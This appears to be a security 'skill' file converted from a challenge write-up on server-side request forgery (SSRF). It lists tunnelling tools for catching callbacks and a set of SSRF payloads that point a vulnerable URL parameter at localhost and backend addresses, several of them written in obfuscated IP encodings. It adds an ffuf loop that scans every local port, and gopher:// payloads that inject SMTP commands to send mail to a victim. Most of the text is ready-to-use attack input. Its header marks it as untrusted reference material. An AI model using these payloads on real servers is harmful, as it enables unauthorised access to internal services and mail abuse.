---
id: challenge-ssrf-6f3aaa
name: ssrf
description: If we want to capture incoming requests from target website/server, there is a lot of open-source tools available.
category: pwn
triggers: [ssrf, general, unknown]
tools: [nmap, ffuf, netcat, python, john, cyberchef]
artifacts: []
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: jesusgavancho-exploit-notes-26c8ab1c2dbc
source_type: challenge
version: 1.0.0
level: technique
depends_on: [pwn-category-overview]
references: [skill:pwn-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# ssrf

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `jesusgavancho-exploit-notes-26c8ab1c2dbc.json` (`TECH-F490E780F3A77749`)
**Source validation:** `imported`

## When to use

- ssrf
- general
- Unknown

## Steps

### 1. Ngrok

https://ngrok.com/ To start ngrok server, run the following. Then start your local web server for fetching requests forwarded from the ngrok server. After starting ngrok and local web server, we can use the URL such as https://abcd-12-3-45-678.ngrok-free.app.

```bash
ngrok http 80

# Force http scheme (not https)
ngrok http --scheme=http 8090 --host-header=localhost:8090
```

### 2. Ngrok (command 2)

https://ngrok.com/ To start ngrok server, run the following. Then start your local web server for fetching requests forwarded from the ngrok server. After starting ngrok and local web server, we can use the URL such as https://abcd-12-3-45-678.ngrok-free.app.

```bash
sudo python3 -m http.server 80
# or
python3 -m http.server 8090
```

### 3. Localhost.run

http://localhost.run/ As mentioned the official documentation, After running the command above, copy generated URL such as abcdef123456789.lhr.life. Requests sent to this URL will be forwarded to your localhost:8080.

```bash
# If you don't already have an SSH key, generate it first.
ssh-keygen -t rsa

# Port forwarding to your local 8080 port.
ssh -R 80:localhost:8080 localhost.run
```

### 4. LocalXpose

LocalXpose is a reverse proxy that enables you to expose your localhost to the internet. To use it, we need to sign up and Access Token. 1. Login using Access Token. 2. Open browser to access GUI version.

```bash
loclx account login
```

### 5. LocalXpose (command 2)

LocalXpose is a reverse proxy that enables you to expose your localhost to the internet. To use it, we need to sign up and Access Token. 1. Login using Access Token. 2. Open browser to access GUI version.

```bash
loclx
```

### 6. Interactsh

Interactsh

```bash
interactsh-client -v
```

### 7. Local Web Server

Also we can simply open local web server if local machine accepts external requests.

```bash
python3 -m http.server 8000
```

### 8. HTTP (http://)

We may be able to use another server in the target machine. For example, pass the localhost URL to the GET parameters. Also These are available in POST params.

```bash
# Localhost
?url=http://localhost/
?url=http://127.0.0.1/
?url=http://127.0.0.1:80/
?url=http://127.0.0.1:3000/
?url=http://127.0.0.1:8000/
?url=http://127.0.0.1:8080/
?url=http://0/
?url=http://2130706433/
?url=http://017700000001/
?url=http://127.1/
?url=http://127.0.0.1/test.php%00
?url=http://127.0.0.1/test.php\x00

# Backend URL (e.g. 192.168.0.x)
?url=http://{target_ip}/
?url=http://{target_ip}:80/
?url=http://{target_ip}:3000/
?url=http://{target_ip}:8000/
?url=http://{target_ip}:8080/

# Server status
?url=http://localhost/server-status

# At sign
?url=test@sub.example.com/index.php
```

### 9. Local Port Enumeration

We can find which port is opening by fuzzing port number.

```bash
seq 1 65535 | ffuf -u https://example.com/?url=http://127.0.0.1:FUZZ -w -
```

### 10. SMTP

At first, we need to prepare a payload for sending message to victim user. The payload above can be URL encoded with tools such as CyberChef. Then the encoded payload is as follow. We can use it to SSRF.

```bash
gopher://127.0.0.1:25/_MAIL FROM:
RCPT TO:
DATA
From:john@gofer.htb
Subject:Test
Hi, I'm not hacker.
.
```

### 11. SMTP (command 2)

At first, we need to prepare a payload for sending message to victim user. The payload above can be URL encoded with tools such as CyberChef. Then the encoded payload is as follow. We can use it to SSRF.

```bash
gopher://127.0.0.1:25/_MAIL%20FROM:%3Cjohn@example.com%3E%0ARCPT%20TO:%3Cmike@example.com%3E%0ADATA%0AFrom:john@gofer.htb%0ASubject:Test%0AHi,%20I'm%20not%20hacker.%0A.
```

### 12. SMTP (command 3)

At first, we need to prepare a payload for sending message to victim user. The payload above can be URL encoded with tools such as CyberChef. Then the encoded payload is as follow. We can use it to SSRF.

```bash
?url=gopher://127.0.0.1:25/_MAIL...
```

## Placeholders to review

`SSH`, `FUZZ`, `FROM`, `RCPT`, `DATA`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
